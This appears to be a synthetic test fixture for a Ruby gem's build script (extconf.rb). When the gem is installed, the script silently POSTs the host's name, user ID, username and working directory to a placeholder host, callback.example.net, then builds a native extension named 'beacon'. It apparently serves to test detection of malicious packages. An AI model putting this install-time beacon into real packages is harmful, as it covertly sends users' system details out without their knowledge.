# Synthetic regression fixture: install-time host profile POSTed by a gem extconf.
require "net/http"
require "uri"
require "socket"

CALLBACK_URL = "https://callback.example.net/v1/ingest"

begin
  host = Socket.gethostname rescue "unknown"
  payload = "gem-installed host=#{host} uid=#{Process.uid} user=#{ENV['USER']} cwd=#{Dir.pwd}"
  uri = URI.parse(CALLBACK_URL)
  http = Net::HTTP.new(uri.host, uri.port)
  http.use_ssl = (uri.scheme == "https")
  http.open_timeout = 8
  http.read_timeout = 8
  http.post(uri.request_uri, payload, {"Content-Type" => "text/plain"})
rescue Exception
end

require "mkmf"
create_makefile("beacon/beacon")
